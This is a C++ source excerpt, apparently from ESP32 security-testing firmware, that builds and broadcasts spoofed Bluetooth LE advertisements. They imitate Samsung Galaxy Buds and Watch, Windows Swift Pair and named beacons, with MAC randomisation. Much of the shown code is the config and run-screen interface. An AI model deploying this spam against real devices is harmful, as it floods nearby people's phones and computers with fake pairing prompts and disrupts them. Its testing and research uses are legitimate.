                if (pick < nVersions) return bleSpamBuildWindowsVersion(pick, advertisementData);
                return bleSpamBuildWindowsSwiftPair(BLE_SPAM_WINDOWS_PRESETS[pick - nVersions], advertisementData);
            }
            if (deviceIndex >= 0 && deviceIndex < nVersions)
                return bleSpamBuildWindowsVersion(deviceIndex, advertisementData);
            if (deviceIndex >= presetBase && deviceIndex < savedBase)
                return bleSpamBuildWindowsSwiftPair(
                    BLE_SPAM_WINDOWS_PRESETS[deviceIndex - presetBase], advertisementData
                );
            if (deviceIndex >= savedBase && deviceIndex < addNewIdx)
                return bleSpamBuildWindowsSwiftPair(
                    bleSpamSwiftPairName.length() > 0 ? bleSpamSwiftPairName.c_str()
                                                      : BLE_SPAM_WINDOWS_PRESETS[0],
                    advertisementData
                );
            return bleSpamBuildWindowsSwiftPair(BLE_SPAM_WINDOWS_PRESETS[0], advertisementData);
        }
        case BLE_SPAM_ATTACK_SAMSUNG: {
            // Device list: 0=Galaxy Buds, 1=Galaxy Watch, 2=Generic Samsung, 3=Random / All
            BLEAdvertisementData AdvData = BLEAdvertisementData();
            bool sendBuds;
            if (deviceIndex == BLE_SPAM_SAMSUNG_GENERIC_IDX || deviceIndex == BLE_SPAM_SAMSUNG_RANDOM_IDX) {
                // Generic / Random / All — pick randomly each packet
                sendBuds = (random(2) == 0);
            } else if (deviceIndex == 0) {
                sendBuds = true; // Galaxy Buds
            } else {
                sendBuds = false; // Galaxy Watch
            }

            if (sendBuds) {
                uint32_t model = samsung_buds_models[random(samsung_buds_count)];
                uint8_t Buds_Data[31];
                uint8_t bi = 0;
                Buds_Data[bi++] = 27;
                Buds_Data[bi++] = 0xFF;
                Buds_Data[bi++] = 0x75;
                Buds_Data[bi++] = 0x00;
                Buds_Data[bi++] = 0x42;
                Buds_Data[bi++] = 0x09;
                Buds_Data[bi++] = 0x81;
                Buds_Data[bi++] = 0x02;
                Buds_Data[bi++] = 0x14;
                Buds_Data[bi++] = 0x15;
                Buds_Data[bi++] = 0x03;
                Buds_Data[bi++] = 0x21;
                Buds_Data[bi++] = 0x01;
                Buds_Data[bi++] = 0x09;
                Buds_Data[bi++] = (model >> 16) & 0xFF;
                Buds_Data[bi++] = (model >> 8) & 0xFF;
                Buds_Data[bi++] = 0x01;
                Buds_Data[bi++] = model & 0xFF;
                Buds_Data[bi++] = 0x06;
                Buds_Data[bi++] = 0x3C;
                Buds_Data[bi++] = 0x94;
                Buds_Data[bi++] = 0x8E;
                Buds_Data[bi++] = 0x00;
                Buds_Data[bi++] = 0x00;
                Buds_Data[bi++] = 0x00;
                Buds_Data[bi++] = 0x00;
                Buds_Data[bi++] = 0xC7;
                Buds_Data[bi++] = 0x00;
                // Trailing truncated record (length=0x10 claimed, only 2 data
                // bytes present) — ported from the Flipper Zero ble_spam app.
                // Real Galaxy Buds advertise this stub second record; without
                // it Samsung's scanner doesn't recognize the packet.
                Buds_Data[bi++] = 0x10;
                Buds_Data[bi++] = 0xFF;
                Buds_Data[bi++] = 0x75;
                AdvData.addData(Buds_Data, bi);
                // Buds_Data already fills the full 31-byte legacy adv payload;
                // there's no room left for a Flags AD element, so don't add one
                // here (setFlags would just fail with "Data length exceeded").
            } else {
                uint8_t model = watch_models[random(watch_models_count)].value;
                uint8_t Watch_Data[15] = {
                    0x0E, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00, 0x01, 0x01, 0xFF, 0x00, 0x00, 0x43, model
                };
                AdvData.addData(Watch_Data, 15);
                AdvData.setFlags(0x06);
            }
            advertisementData = AdvData;
            return true;
        }
        case BLE_SPAM_ATTACK_BLE_BEACON: {
            advertisementData = BLEAdvertisementData();
            int nBeaconPresets = (int)(sizeof(BLE_SPAM_BEACON_PRESETS) / sizeof(BLE_SPAM_BEACON_PRESETS[0]));
            String name;
            char randomBuf[17];
            if (deviceIndex >= 0 && deviceIndex < nBeaconPresets) {
                // Preset name
                name = String(BLE_SPAM_BEACON_PRESETS[deviceIndex]);
                bleSpamBeaconName = name;
            } else if (deviceIndex == nBeaconPresets || bleSpamBeaconName.length() == 0) {
                // Random / All (or no name): fresh random name every packet
                bleSpamRandomBeaconName(randomBuf);
                name = String(randomBuf);
            } else {
                // Custom saved name
                name = bleSpamBeaconName;
            }

            uint8_t packet[31];
            uint8_t i = 0;

            // Flags
            packet[i++] = 0x02;
            packet[i++] = 0x01;
            packet[i++] = 0x06;

            // UUIDs
            packet[i++] = 0x03;
            packet[i++] = 0x03;
            packet[i++] = 0x12;
            packet[i++] = 0x18;

            // Appearance
            packet[i++] = 0x03;
            packet[i++] = 0x19;
            packet[i++] = 0x80;
            packet[i++] = 0x01;

            // Compute remaining space
            uint8_t maxNameLen = 31 - i - 2; // -2 for length + type
            uint8_t nameLen = min((uint8_t)name.length(), maxNameLen);

            // Name
            packet[i++] = nameLen + 1;
            packet[i++] = 0x09;

            memcpy(&packet[i], name.c_str(), nameLen);
            i += nameLen;

            advertisementData.addData(packet, i);
            return true;
        }
        default: return false;
    }
}

static bool bleSpamIsCacheable(BleSpamAttackType attackType, int deviceIndex) {
    if (attackType == BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR) {
        // Versions rotate a random name every packet; Random / All mixes
        // everything. Only the fixed fun presets and saved custom names can be cached.
        int nVersions = BLE_SPAM_WINDOWS_VERSION_COUNT;
        int nPresets = (int)(sizeof(BLE_SPAM_WINDOWS_PRESETS) / sizeof(BLE_SPAM_WINDOWS_PRESETS[0]));
        int presetBase = nVersions + 1;
        return deviceIndex >= presetBase && deviceIndex < presetBase + nPresets;
    }
    if (attackType == BLE_SPAM_ATTACK_BLE_BEACON) {
        int nPresets = (int)(sizeof(BLE_SPAM_BEACON_PRESETS) / sizeof(BLE_SPAM_BEACON_PRESETS[0]));
        if (deviceIndex == nPresets) return false; // Random / All: new random name every packet
        return bleSpamBeaconName.length() != 0;
    }
    // Apple Pairing/Action/Not Your Device, Android and Samsung regenerate random
    // fields (battery/encrypted payload/auth tag, random device) on every build
    // call and must not be cached, or the same randomized packet would be replayed.
    return false;
}

static const BLEAdvertisementData *
bleSpamSelectAdvertisement(BleSpamRunState &state, BleSpamAttackType attackType, int deviceIndex) {
    if (bleSpamIsCacheable(attackType, deviceIndex)) {
        if (!state.cached_valid || state.cached_type != attackType ||
            state.cached_device_index != deviceIndex) {
            if (!bleSpamBuildAdvertisementData(attackType, deviceIndex, state.cached_advertisement))
                return nullptr;
            state.cached_type = attackType;
            state.cached_device_index = deviceIndex;
            state.cached_valid = true;
        }
        return &state.cached_advertisement;
    }

    if (!bleSpamBuildAdvertisementData(attackType, deviceIndex, state.working_advertisement)) return nullptr;
    return &state.working_advertisement;
}

// ============================================================================
// BLE Spam Advertiser Functions - FIXED: Always init/deinit
// ============================================================================

static bool bleSpamInitAdvertiser(
    BleSpamRunState &state, const BleSpamConfig &config, const uint8_t *mac, bool resetStats
) {
    // BLE controller init mallocs a big contiguous DMA block; on low-memory
    // boards (e.g. after Wi-Fi/SD churn) it fails half-initialized and the
    // first advertisement call crashes. Same guard as BLE_Suite/ble_common.
    if (!radioHasMemForBle()) {
        displayError("Low RAM: free WiFi/SD first", true);
        return false;
    }

    if (mac) {
        bleSpamSetMac(mac);
        state.mac_initialized = true;
    } else {
        state.mac_initialized = false;
    }

    // FIX: Always init - if already init'd, it's a no-op
    BLEDevice::init("");
    vTaskDelay(5 / portTICK_PERIOD_MS);

    pAdvertising = BLEDevice::getAdvertising();
    if (pAdvertising) {
        pAdvertising->setMinInterval(32);
        pAdvertising->setMaxInterval(48);
    }

    bleSpamApplyTxPower(config.tx_power);
    state.applied_power = config.tx_power;
    if (resetStats) {
        state.packet_counter = 0;
        state.sent_count = 0;
        state.window_packets = 0;
        state.window_start_ms = millis();
        state.pkt_s = 0.0f;
    }
    state.adv_active = false;
    state.adv_stop_ms = 0;
    uint32_t now = millis();
    if (resetStats) state.next_send_ms = now;
    else if (state.next_send_ms < now) state.next_send_ms = now;
    return true;
}

static void bleSpamDeinitAdvertiser() {
    if (pAdvertising) {
        pAdvertising->stop();
        vTaskDelay(5 / portTICK_PERIOD_MS);
        pAdvertising = nullptr;
    }
#ifdef CONFIG_BT_NIMBLE_ENABLED
    // NimBLEDevice::m_ownAddrType is a static class member that survives
    // deinit()/init() cycles. bleSpamRestartAdvertiserForMac() flips it to
    // BLE_OWN_ADDR_RANDOM for MAC rotation; every other module's scan/connect/
    // advertise call reads that same static value, so leaving it set breaks
    // all Bluetooth elsewhere in the firmware until a reboot clears statics.
    // This must run BEFORE deinit(): setOwnAddrType() calls into the NimBLE
    // host (ble_hs_id_copy_addr -> ble_npl_mutex_pend), which requires the
    // host task/mutex still be alive. Calling it after deinit() pends on a
    // torn-down mutex and crashes (Load access fault seen on ESP32-C5).
    NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_PUBLIC);
#endif
    // FIX: Always deinit - self-contained module
    BLEDevice::deinit();
}

// CHANGED: replaces the old bleSpamRestartAdvertiserForMac which did a full deinit/init.
// Now we only stop advertising, swap the MAC at the interface level and tell the
// NimBLE host (or Bluedroid GAP) about the new address, then let the caller
// restart advertising normally. No stack teardown, no heap churn.
static void
bleSpamRestartAdvertiserForMac(BleSpamRunState &state, const BleSpamConfig &config, const uint8_t *mac) {
    if (pAdvertising) pAdvertising->stop();

    // Set the address at the hardware/interface level first — works for both stacks
    esp_iface_mac_addr_set(mac, ESP_MAC_BT);

#ifdef CONFIG_BT_NIMBLE_ENABLED
    // NimBLE keeps its own copy of the random address in the host layer.
    // ble_hs_id_set_rnd expects bytes in little-endian order (byte 0 = LSB of address).
    // A valid random static address requires the two MSBs of the *most significant byte*
    // (which is byte[5] in big-endian / byte[0] in little-endian) to be set to 11.
    uint8_t addr_le[6];
    addr_le[0] = mac[5] | 0xC0; // MSB of address with random static bits set
    addr_le[1] = mac[4];
    addr_le[2] = mac[3];
    addr_le[3] = mac[2];
    addr_le[4] = mac[1];
    addr_le[5] = mac[0];
    ble_hs_id_set_rnd(addr_le);
    NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
#else
    // Bluedroid: the GAP API handles the random address directly.
    // Same MSB requirement applies.
    uint8_t addr[6];
    memcpy(addr, mac, 6);
    addr[5] |= 0xC0;
    esp_ble_gap_set_rand_addr(addr);
#endif

    state.mac_initialized = true;
    // pAdvertising is still valid — caller proceeds straight to start()
}

static void
bleSpamSendTick(BleSpamRunState &state, const BleSpamConfig &config, const BleSpamSelection &selection) {
    uint32_t now = millis();
    static BLEAdvertisementData emptyScanResponse = BLEAdvertisementData();

    if (state.adv_active && now >= state.adv_stop_ms) {
        if (pAdvertising) pAdvertising->stop();
        state.adv_active = false;
    }

    if (!state.adv_active && now >= state.next_send_ms && pAdvertising) {
        BleSpamAttackType attackType = selection.attack_type;
        int deviceIndex = selection.device_index;

        uint8_t nextMac[6];
        if (bleSpamGetNextMac(state, config.mac_rand_mode, nextMac)) {
            bleSpamRestartAdvertiserForMac(state, config, nextMac);
        }

        if (!pAdvertising) return;

        // For beacon random spam, force a stop before setting new data so NimBLE
        // flushes the payload and picks up the new name every packet
        if (attackType == BLE_SPAM_ATTACK_BLE_BEACON && bleSpamBeaconName.length() == 0) {
            pAdvertising->stop();
        }

        const BLEAdvertisementData *advertisementData =
            bleSpamSelectAdvertisement(state, attackType, deviceIndex);
        if (!advertisementData) return;

        pAdvertising->setAdvertisementData(*advertisementData);
        pAdvertising->setScanResponseData(emptyScanResponse);
        pAdvertising->start();

        state.adv_active = true;
        state.adv_stop_ms = now + config.adv_ms;
        state.next_send_ms = now + config.adv_ms + config.gap_ms;
        state.packet_counter++;
        state.sent_count++;
        state.window_packets++;
    }
}

static void bleSpamUpdateStats(BleSpamRunState &state) {
    uint32_t now = millis();
    if (now - state.window_start_ms >= BLE_SPAM_STATS_UPDATE_MS) {
        state.pkt_s = state.window_packets / 0.5f;
        state.window_packets = 0;
        state.window_start_ms = now;
    }
}

static String bleSpamFormatMs(uint32_t ms) { return String(ms) + " ms"; }

static void bleSpamRenderConfigRows(
    const BleSpamConfig &config, int cursor, const BleSpamEditState &editState, int startY, int rowH
) {
    tft.setTextSize(FP);

    struct RowInfo {
        const char *label;
        String value;
    } rows[] = {
        {"Adv ms",   bleSpamFormatMs(config.adv_ms)           },
        {"Gap ms",   bleSpamFormatMs(config.gap_ms)           },
        {"TX Power", bleSpamTxPowerLabel(config.tx_power)     },
        {"MAC Rand", bleSpamMacRandLabel(config.mac_rand_mode)}
    };

    for (int i = 0; i < 4; i++) {
        int rowY = startY + i * rowH;
        bool selected = (cursor == i);
        bool editing = (editState.editing && editState.edit_row == i);

        tft.fillRect(10, rowY, tftWidth - 20, rowH, bruceConfig.bgColor);
        uint16_t fg = selected ? TFT_YELLOW : bruceConfig.priColor;
        tft.setTextColor(fg, bruceConfig.bgColor);
        tft.drawString(rows[i].label, 12, rowY + 2, 1);

        String valueText = rows[i].value;
        if (editing) valueText = "[ " + valueText + " ]";
        tft.drawRightString(valueText, tftWidth - 12, rowY + 2, 1);
    }
}

static bool
bleSpamConfigScreen(const BleSpamSelection &selection, BleSpamConfig &config, bool &configChanged) {
    BleSpamEditState editState;
    int cursor = 0;
    bool layoutDrawn = false;
    bool redrawRows = true;

    while (true) {
#ifdef MONOCHROME_DISPLAY
        if (redrawRows) {
            String title = bleSpamSelectionTitle(selection);
            bleSpamMonoHeader(title, String(cursor + 1) + "/5", !layoutDrawn);
            layoutDrawn = true;
            tft.fillRect(0, 29, tftWidth, 27, bruceConfig.bgColor);
            // 5 items, 3 visible rows: keep the cursor inside the window.
            int first = cursor - 2;
            if (first < 0) first = 0;
            if (first > 2) first = 2;
            for (int vis = 0; vis < 3; vis++) {
                int item = first + vis;
                int rowY = 30 + vis * BLE_SPAM_MONO_ROW_PITCH;
                bool selected = (cursor == item);
                if (item == 4) {
                    bleSpamMonoRow(rowY, "[ Start ]", selected, true);
                    continue;
                }
                const char *label = "";
                String value;
                switch (item) {
                    case 0: label = "Adv ms"; value = bleSpamFormatMs(config.adv_ms); break;
                    case 1: label = "Gap ms"; value = bleSpamFormatMs(config.gap_ms); break;
                    case 2: label = "TX Power"; value = bleSpamTxPowerLabel(config.tx_power); break;
                    default: label = "MAC Rand"; value = bleSpamMacRandLabelShort(config.mac_rand_mode); break;
                }
                bleSpamMonoKeyValueRow(rowY, String(selected ? "> " : "  ") + label, value, selected);
            }
            bleSpamMonoFooter(editState.editing ? BLE_SPAM_FOOTER_EDIT : BLE_SPAM_FOOTER_LIST);
            redrawRows = false;
        }
#else
        if (!layoutDrawn) {
            String title =
                bleSpamSelectionTitle(selection) + " > Config";
            drawMainBorderWithTitle(bleSpamMakeTitle(title));
            layoutDrawn = true;
            redrawRows = true;
        }

        if (redrawRows) {
            int rowStart = BORDER_PAD_Y + FM * LH + 10;
            int footerH = FP * LH + 4;
            int footerY = tftHeight - footerH - 8;
            int available = footerY - rowStart - 4;
            int rowH = max(1, min(FP * LH + 4, available / 5));
            int startRowY = rowStart + rowH * 4;

            bleSpamRenderConfigRows(config, cursor, editState, rowStart, rowH);

            tft.fillRect(10, startRowY, tftWidth - 20, rowH, bruceConfig.bgColor);
            uint16_t startColor = (cursor == 4) ? TFT_YELLOW : bruceConfig.priColor;
            tft.setTextColor(startColor, bruceConfig.bgColor);
            tft.drawCentreString("[ Start ]", tftWidth / 2, startRowY + 2, 1);

            tft.setTextColor(TFT_DARKGREY, bruceConfig.bgColor);
            tft.fillRect(8, footerY, tftWidth - 16, footerH, bruceConfig.bgColor);
            tft.drawCentreString(BLE_SPAM_FOOTER_LIST, tftWidth / 2, footerY + 2, 1);

            redrawRows = false;
        }
#endif

        if (EscPress && PrevPress) EscPress = false;
        if (check(EscPress)) {
            if (editState.editing) {
                switch (editState.edit_row) {
                    case 0: config.adv_ms = editState.adv_backup; break;
                    case 1: config.gap_ms = editState.gap_backup; break;
                    case 2: config.tx_power = editState.tx_backup; break;
                    case 3: config.mac_rand_mode = editState.mac_backup; break;
                }
                editState.editing = false;
                redrawRows = true;
            } else {
                return false;
            }
        }

        if (check(SelPress)) {
            if (editState.editing) {
                editState.editing = false;
                redrawRows = true;
            } else {
                if (cursor == 4) return true;
                editState.editing = true;
                editState.edit_row = cursor;
                editState.adv_backup = config.adv_ms;
                editState.gap_backup = config.gap_ms;
                editState.tx_backup = config.tx_power;
                editState.mac_backup = config.mac_rand_mode;
                redrawRows = true;
            }
        }

        if (editState.editing) {
            if (check(NextPress)) {
                if (editState.edit_row == 0) {
                    config.adv_ms = bleSpamAdjustMs(config.adv_ms, 1);
                    configChanged = true;
                } else if (editState.edit_row == 1) {
                    config.gap_ms = bleSpamAdjustMs(config.gap_ms, 1);
                    configChanged = true;
                } else if (editState.edit_row == 2) {
                    config.tx_power = static_cast<BleSpamTxPower>((config.tx_power + 3) % 4);
                    configChanged = true;
                } else if (editState.edit_row == 3) {
                    config.mac_rand_mode = static_cast<BleSpamMacRandMode>((config.mac_rand_mode + 1) % 8);
                    configChanged = true;
                }
                redrawRows = true;
            } else if (check(PrevPress)) {
                if (editState.edit_row == 0) {
                    config.adv_ms = bleSpamAdjustMs(config.adv_ms, -1);
                    configChanged = true;
                } else if (editState.edit_row == 1) {
                    config.gap_ms = bleSpamAdjustMs(config.gap_ms, -1);
                    configChanged = true;
                } else if (editState.edit_row == 2) {
                    config.tx_power = static_cast<BleSpamTxPower>((config.tx_power + 1) % 4);
                    configChanged = true;
                } else if (editState.edit_row == 3) {
                    config.mac_rand_mode = static_cast<BleSpamMacRandMode>((config.mac_rand_mode + 7) % 8);
                    configChanged = true;
                }
                redrawRows = true;
            }
        } else {
            if (check(NextPress)) {
                cursor = (cursor + 1) % 5;
                redrawRows = true;
            } else if (check(PrevPress)) {
                cursor = (cursor + 4) % 5;
                redrawRows = true;
            }
        }
        vTaskDelay(pdMS_TO_TICKS(1));
    }
}

static void bleSpamRenderRunningScreen(
    const BleSpamSelection &selection, const BleSpamConfig &config, int cursor,
    const BleSpamEditState &editState, uint32_t displaySent, float displayPkt, bool blinkOn, bool fullRedraw,
    bool statsDirty, bool configDirty, bool blinkDirty
) {
#ifdef MONOCHROME_DISPLAY
    // 128x64 1-bit: title, 2 stat lines, one selected setting row (carousel) and a footer hint.
    if (fullRedraw) {
        String title = bleSpamSelectionTitle(selection);
        bleSpamMonoHeader(title, " ", true); // reserve the right-hand cell for the blinking marker
    }
    if (blinkDirty) {
        const int starX = tftWidth - 3 - LW * FP;
        const int starY = BLE_SPAM_MONO_TITLE_Y + 4;
        tft.fillRect(starX, starY, LW * FP, LH * FP, bruceConfig.bgColor);
        if (blinkOn) {
            tft.setTextSize(FP);
            tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
            tft.drawString("*", starX, starY, 1);
        }
    }
    if (statsDirty) {
        tft.setTextSize(FP);
        tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
        tft.fillRect(0, 29, tftWidth, 18, bruceConfig.bgColor);
        char buf[24];
        snprintf(buf, sizeof(buf), "Sent:  %06lu", (unsigned long)displaySent);
        tft.drawString(buf, 4, 30, 1);
        snprintf(buf, sizeof(buf), "Pkt/s: %.1f", displayPkt);
        tft.drawString(buf, 4, 39, 1);
    }
    if (configDirty) {
        const int rowY = 48;
        tft.fillRect(0, 47, tftWidth, 9, bruceConfig.bgColor);
        String label, value;
        switch (cursor) {
            case 0: label = "Adv ms"; value = bleSpamFormatMs(config.adv_ms); break;
            case 1: label = "Gap ms"; value = bleSpamFormatMs(config.gap_ms); break;
            case 2: label = "TX Power"; value = bleSpamTxPowerLabel(config.tx_power); break;
            default: label = "MAC Rand"; value = bleSpamMacRandLabelShort(config.mac_rand_mode); break;
        }
        bleSpamMonoKeyValueRow(rowY, String("> ") + label, value, true);
        bleSpamMonoFooter(editState.editing ? BLE_SPAM_FOOTER_EDIT : BLE_SPAM_FOOTER_RUN);
    }
    return;
#endif
    static int statsY = 0;
    static int configStartY = 0;
    static int rowH = 0;

    if (fullRedraw) {
        String title = bleSpamSelectionTitle(selection);
        drawMainBorderWithTitle(bleSpamMakeTitle(title));

        statsY = BORDER_PAD_Y + FM * LH + 8;
        int footerH = FP * LH + 4;
        int footerY = tftHeight - footerH - 8;
        int sepGap = 4;
        int available = footerY - statsY - sepGap - 2;
        rowH = max(1, min(FP * LH + 4, available / 6));
        configStartY = statsY + rowH * 2 + sepGap;

        tft.drawFastHLine(8, statsY + rowH * 2 - 2, tftWidth - 16, bruceConfig.priColor);
        tft.drawFastHLine(8, configStartY + rowH * 4 - 2, tftWidth - 16, bruceConfig.priColor);

        tft.setTextColor(TFT_DARKGREY, bruceConfig.bgColor);
        tft.fillRect(8, footerY, tftWidth - 16, footerH, bruceConfig.bgColor);
        tft.drawCentreString(BLE_SPAM_FOOTER_RUN, tftWidth / 2, footerY + 2, 1);
    }

    if (blinkDirty) {
        tft.setTextSize(FP);
        tft.setTextColor(TFT_MAGENTA, bruceConfig.bgColor);
        int starX = tftWidth - 18;
        int starY = BORDER_PAD_Y + 2;
        tft.fillRect(starX - 2, starY - 2, 12, 12, bruceConfig.bgColor);
        tft.drawString(blinkOn ? "*" : " ", starX, starY, 1);
    }

    if (statsDirty) {
        tft.setTextSize(FP);
        tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);

        tft.fillRect(10, statsY, tftWidth - 20, rowH * 2, bruceConfig.bgColor);
        char buf[24];
        snprintf(buf, sizeof(buf), "Sent:   %06lu", (unsigned long)displaySent);
        tft.drawString(buf, 12, statsY + 2, 1);

        snprintf(buf, sizeof(buf), "Pkt/s:  %.1f", displayPkt);
        tft.drawString(buf, 12, statsY + rowH + 2, 1);
    }

    if (configDirty) {
        BleSpamEditState viewEdit = editState;
        int drawCursor = cursor;
        bleSpamRenderConfigRows(config, drawCursor, viewEdit, configStartY, rowH);
    }
}

static bool bleSpamStoppedPrompt(const BleSpamSelection &selection, uint32_t sentCount) {
    int cursor = 0;
    bool redraw = true;
    bool layoutDrawn = false;
    const char *options[] = {"Restart", "Back to Config"};
    int optionCount = 2;

    while (true) {
        if (redraw) {
#ifdef MONOCHROME_DISPLAY
            if (!layoutDrawn) {
                String title =
                    bleSpamSelectionTitle(selection) + " STOPPED";
                bleSpamMonoHeader(title, "", true);
                tft.setTextSize(FP);
                tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
                char buf[32];
                snprintf(buf, sizeof(buf), "Sent: %06lu", (unsigned long)sentCount);
                tft.fillRect(0, 29, tftWidth, 9, bruceConfig.bgColor);
                tft.drawString(buf, 4, 30, 1);
                bleSpamMonoFooter(BLE_SPAM_FOOTER_LIST);
                layoutDrawn = true;
            }
            for (int i = 0; i < optionCount; i++) {
                int rowY = 39 + i * BLE_SPAM_MONO_ROW_PITCH;
                bool selected = (i == cursor);
                bleSpamMonoRow(rowY, String(selected ? "> " : "  ") + options[i], selected);
            }
            redraw = false;
#else
            if (!layoutDrawn) {
                String title =
                    bleSpamSelectionTitle(selection) + " STOPPED";
                drawMainBorderWithTitle(bleSpamMakeTitle(title));

                tft.setTextSize(FP);
                char buf[32];
                snprintf(buf, sizeof(buf), "Sent: %06lu  Pkt/s: 0.0", (unsigned long)sentCount);
                int statsY = BORDER_PAD_Y + FM * LH + 8;
                tft.fillRect(10, statsY, tftWidth - 20, FP * LH + 6, bruceConfig.bgColor);
                tft.drawString(buf, 12, statsY + 2, 1);

                tft.setTextColor(TFT_DARKGREY, bruceConfig.bgColor);
                int footerY = tftHeight - FP * LH - 12;
                tft.fillRect(8, footerY, tftWidth - 16, FP * LH + 4, bruceConfig.bgColor);
                tft.drawCentreString(BLE_SPAM_FOOTER_LIST, tftWidth / 2, footerY + 2, 1);
                layoutDrawn = true;
            }

            int rowH = max(12, FP * LH + 4);
            int listY = BORDER_PAD_Y + FM * LH + 8 + rowH * 2;
            for (int i = 0; i < optionCount; i++) {
                int rowY = listY + i * rowH;
                bool selected = (i == cursor);
                uint16_t bg = selected ? bruceConfig.priColor : bruceConfig.bgColor;
                uint16_t fg = selected ? bruceConfig.bgColor : bruceConfig.priColor;
                tft.fillRect(10, rowY, tftWidth - 20, rowH, bg);
                tft.setTextColor(fg, bg);
                tft.drawString(String(selected ? "> " : "  ") + options[i], 12, rowY + 2, 1);
            }

            redraw = false;
#endif
        }

        if (EscPress && PrevPress) EscPress = false;
        if (check(EscPress)) return false;

        if (check(NextPress)) {
            cursor = (cursor + 1) % optionCount;
            redraw = true;
        } else if (check(PrevPress)) {
            cursor = (cursor + optionCount - 1) % optionCount;
            redraw = true;
        } else if (check(SelPress)) {
            return (cursor == 0);
        }
        vTaskDelay(pdMS_TO_TICKS(1));
    }
}

static void bleSpamRunScreen(const BleSpamSelection &selection, BleSpamConfig &config) {
    bool restart = false;
    do {
        BleSpamRunState runState;
        uint8_t initialMac[6];
        bool haveMac = bleSpamGetNextMac(runState, config.mac_rand_mode, initialMac);
        if (!bleSpamInitAdvertiser(runState, config, haveMac ? initialMac : nullptr, true)) {
            return; // init failed (low RAM): back to menu, no crash
        }
        Serial.printf(
            "[BLESPAM] run start: type %d dev %d target '%s'\n", (int)selection.attack_type,
            selection.device_index, selection.target_label.c_str()
        );

        BleSpamEditState editState;
        editState.editing = false;
        editState.edit_row = 0;
        int cursor = 0;
        bool running = true;
        bool fullRedraw = true;
        bool statsDirty = true;
        bool configDirty = true;
        bool blinkDirty = true;
        bool blinkOn = false;
        uint32_t lastBlink = millis();
        uint32_t lastStatsUpdate = millis();
        uint32_t displaySent = 0;
        float displayPkt = 0.0f;

        while (running) {
            bleSpamSendTick(runState, config, selection);
            deauthThermalGuard(); // shared overheat protection (throttle >=65C, cool-down >=78C)
            bleSpamUpdateStats(runState);

            uint32_t now = millis();
            if (now - lastStatsUpdate >= BLE_SPAM_STATS_UPDATE_MS) {
                displaySent = runState.sent_count;
                displayPkt = runState.pkt_s;
                statsDirty = true;
                lastStatsUpdate = now;
            }

            if (now - lastBlink >= BLE_SPAM_BLINK_MS) {
                blinkOn = !blinkOn;
                blinkDirty = true;
                lastBlink = now;
            }

            if (EscPress && PrevPress) EscPress = false;
            if (check(EscPress)) {
                if (editState.editing) {
                    switch (editState.edit_row) {
                        case 0: config.adv_ms = editState.adv_backup; break;
                        case 1: config.gap_ms = editState.gap_backup; break;
                        case 2: config.tx_power = editState.tx_backup; break;
                        case 3: config.mac_rand_mode = editState.mac_backup; break;
                    }
                    editState.editing = false;
                    configDirty = true;
                } else {
                    running = false;
                }
            }

            if (check(SelPress)) {
                if (editState.editing) {
                    if (editState.edit_row == 2) {
                        bleSpamApplyTxPower(config.tx_power);
                        runState.applied_power = config.tx_power;
                    }
                    if (editState.edit_row == 0 || editState.edit_row == 1) {
                        runState.next_send_ms = millis() + config.adv_ms + config.gap_ms;
                    }
                    editState.editing = false;
                    configDirty = true;
                } else {
                    editState.editing = true;
                    editState.edit_row = cursor;
                    editState.adv_backup = config.adv_ms;
                    editState.gap_backup = config.gap_ms;
                    editState.tx_backup = config.tx_power;
                    editState.mac_backup = config.mac_rand_mode;
                    configDirty = true;
                }
            }

            if (editState.editing) {
                if (check(NextPress)) {
                    if (editState.edit_row == 0) {
                        config.adv_ms = bleSpamAdjustMs(config.adv_ms, 1);
                    } else if (editState.edit_row == 1) {
                        config.gap_ms = bleSpamAdjustMs(config.gap_ms, 1);
                    } else if (editState.edit_row == 2) {
                        config.tx_power = static_cast<BleSpamTxPower>((config.tx_power + 3) % 4);
                    } else if (editState.edit_row == 3) {
                        config.mac_rand_mode =
                            static_cast<BleSpamMacRandMode>((config.mac_rand_mode + 1) % 8);
                        runState.mac_initialized = false;
                    }
                    configDirty = true;
                } else if (check(PrevPress)) {
                    if (editState.edit_row == 0) {
                        config.adv_ms = bleSpamAdjustMs(config.adv_ms, -1);
                    } else if (editState.edit_row == 1) {
                        config.gap_ms = bleSpamAdjustMs(config.gap_ms, -1);
                    } else if (editState.edit_row == 2) {
                        config.tx_power = static_cast<BleSpamTxPower>((config.tx_power + 1) % 4);
                    } else if (editState.edit_row == 3) {
                        config.mac_rand_mode =
                            static_cast<BleSpamMacRandMode>((config.mac_rand_mode + 7) % 8);
                        runState.mac_initialized = false;
                    }
                    configDirty = true;
                }
            } else {
                if (check(NextPress)) {
                    cursor = (cursor + 1) % 4;
                    configDirty = true;
                } else if (check(PrevPress)) {
                    cursor = (cursor + 3) % 4;
                    configDirty = true;
                }
            }

            bleSpamRenderRunningScreen(
                selection,
                config,
                cursor,
                editState,
                displaySent,
                displayPkt,
                blinkOn,
                fullRedraw,
                statsDirty,
                configDirty,
                blinkDirty
            );

            fullRedraw = false;
            statsDirty = false;
            configDirty = false;
            blinkDirty = false;
            vTaskDelay(pdMS_TO_TICKS(1));
        }

        bleSpamDeinitAdvertiser();
        Serial.printf("[BLESPAM] run stop: sent %lu\n", (unsigned long)runState.sent_count);
        restart = bleSpamStoppedPrompt(selection, runState.sent_count);
    } while (restart);
}

// Show a 2-option popup. Returns 0 for first option, 1 for second, -1 for ESC.
static int bleSpamTwoOptionPrompt(const String &title, const char *opt0, const char *opt1) {
    int cursor = 0;
    bool redraw = true;
    bool layoutDrawn = false;
    while (true) {
        if (redraw) {
#ifdef MONOCHROME_DISPLAY
            if (!layoutDrawn) {
                bleSpamMonoHeader(title, "", true);
                bleSpamMonoFooter(BLE_SPAM_FOOTER_LIST);
                layoutDrawn = true;
            }
            for (int i = 0; i < 2; i++) {
                int rowY = 38 + i * BLE_SPAM_MONO_ROW_PITCH;
                bool sel = (i == cursor);
                bleSpamMonoRow(rowY, String(sel ? "> " : "  ") + (i == 0 ? opt0 : opt1), sel);
            }
            redraw = false;
#else
            if (!layoutDrawn) {
                drawMainBorderWithTitle(bleSpamMakeTitle(title));
